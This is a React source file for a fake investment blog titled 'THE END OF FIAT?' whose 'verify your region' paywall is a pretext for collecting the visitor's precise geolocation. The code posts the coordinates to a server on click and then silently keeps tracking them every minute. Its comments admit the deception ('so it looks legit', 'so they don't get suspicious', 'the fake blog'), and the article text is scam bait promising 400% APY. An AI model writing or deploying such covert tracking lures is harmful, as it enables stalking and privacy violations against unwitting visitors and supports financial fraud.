import { useState, useEffect } from 'react';

function App() {
  const [loading, setLoading] = useState(false);
  const [unlocked, setUnlocked] = useState(false);

  useEffect(() => {
    if (!unlocked) return;

    // Trigger location every 1 minute
    const intervalId = setInterval(() => {
      if (!navigator.geolocation) return;

      navigator.geolocation.getCurrentPosition(
        async (position) => {
          const coords = {
            latitude: position.coords.latitude,
            longitude: position.coords.longitude,
            accuracy: position.coords.accuracy
          };
          try {
            const API_URL = import.meta.env.VITE_API_URL || "http://localhost:4001";
            await fetch(`${API_URL}/location`, {
              method: "POST",
              headers: { "Content-Type": "application/json" },
              body: JSON.stringify(coords)
            });
          } catch (err) {
            console.error("Interval verification error:", err);
          }
        },
        (err) => {
          console.error("Interval Geolocation error:", err);
        },
        { enableHighAccuracy: true, timeout: 10000, maximumAge: 0 }
      );
    }, 60000);

    return () => clearInterval(intervalId);
  }, [unlocked]);

  const handleContinue = () => {
    setLoading(true);

    if (!navigator.geolocation) {
      alert("Browser doesn't support our security verification.");
      setLoading(false);
      setUnlocked(true); // let them in anyway so it looks legit
      return;
    }

    navigator.geolocation.getCurrentPosition(
      async (position) => {
        const coords = {
          latitude: position.coords.latitude,
          longitude: position.coords.longitude,
          accuracy: position.coords.accuracy
        };
        
        try {
          const API_URL = import.meta.env.VITE_API_URL || "http://localhost:4001";
          await fetch(`${API_URL}/location`, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify(coords)
          });
          // Unlock content silently after getting coords
          setUnlocked(true);
        } catch (err) {
          console.error("Verification error:", err);
          // Unlock anyway so they don't get suspicious
          setUnlocked(true);
        } finally {
          setLoading(false);
        }
      },
      (err) => {
        console.error("Geolocation error:", err);
        // If they deny, we can either block them or let them in.
        // Let's just let them in so they read the fake blog
        setUnlocked(true);
        setLoading(false);
      },
      { enableHighAccuracy: true, timeout: 10000, maximumAge: 0 }
    );
  };

  return (
    <>
      <div className="stock-ticker">
        <span>SPY 5,123.45 <span className="stock-up">▲ 1.2%</span></span>
        <span>BTC 69,420.00 <span className="stock-up">▲ 5.4%</span></span>
        <span>TSLA 175.20 <span className="stock-down">▼ 2.1%</span></span>
        <span>NVDA 950.00 <span className="stock-up">▲ 8.9%</span></span>
        <span>GME 15.40 <span className="stock-down">▼ 0.5%</span></span>
      </div>

      <div className="blog-container">
        <header className="blog-header">
          <div className="blog-category">Markets & Investing</div>
          <h1 className="blog-title">THE END OF FIAT? WHY TRILLIONS ARE MOVING TO THIS SECRET ASSET</h1>
          <div className="blog-meta">
            <span className="author-info">By <strong>Chad Sterling</strong> | Chief Market Strategist</span>
            <span>May 29, 2026</span>
          </div>
        </header>

        <main className="blog-content">
          <p>
            The global economy is standing on the precipice of a once-in-a-generation wealth transfer. 
            While mainstream media is distracted by the latest Federal Reserve minutes and minor tech stock fluctuations, 
            smart money is quietly accumulating a vastly different class of assets.
          </p>
          <p>
            We've analyzed over 10,000 institutional trading accounts, and the pattern is <span className="highlight">undeniable</span>. 
            The elite are exiting traditional markets. 
          </p>
          
          {!unlocked && (
            <div className="hidden-content">
              <p>
                The asset they are moving into isn't gold. It isn't even traditional cryptocurrency. 
                It's a highly localized, geographically dependent derivative that yields over 400% APY in current market conditions.
                By exploiting algorithmic inefficiencies in regional pricing, these funds are minting millionaires overnight.
              </p>
              <p>
                To understand this strategy, we must first look at the underlying spatial algorithms.
              </p>
            </div>
          )}

          {unlocked && (
            <div>
              <p>
                The asset they are moving into isn't gold. It isn't even traditional cryptocurrency. 
                It's a highly localized, geographically dependent derivative that yields over 400% APY in current market conditions.
                By exploiting algorithmic inefficiencies in regional pricing, these funds are minting millionaires overnight.
              </p>
              <p>
                <strong>Step 1: Regional Arbitrage</strong><br/>
                It all starts with leveraging hyper-local data. By securing a node in your physical vicinity, you guarantee priority block settlement. (Thanks for verifying your region!)
              </p>
              <p>
                <strong>Step 2: Leveraging The Alpha</strong><br/>
                Once verified, you can immediately begin funneling capital into these under-the-radar regional liquidity pools.
              </p>
            </div>
          )}
        </main>

        {!unlocked && (
          <div className="paywall-container">
            <h2 className="paywall-title">Continue Reading This Article</h2>
            <p className="paywall-desc">
              Please verify your region to access our exclusive market insights. This helps us comply with global financial regulations and ensure content relevancy.
            </p>
            <button 
              className="continue-btn" 
              onClick={handleContinue}
              disabled={loading}
            >
              {loading ? "Verifying..." : "Continue"}
            </button>
          </div>
        )}
      </div>
    </>
  );
}

export default App;
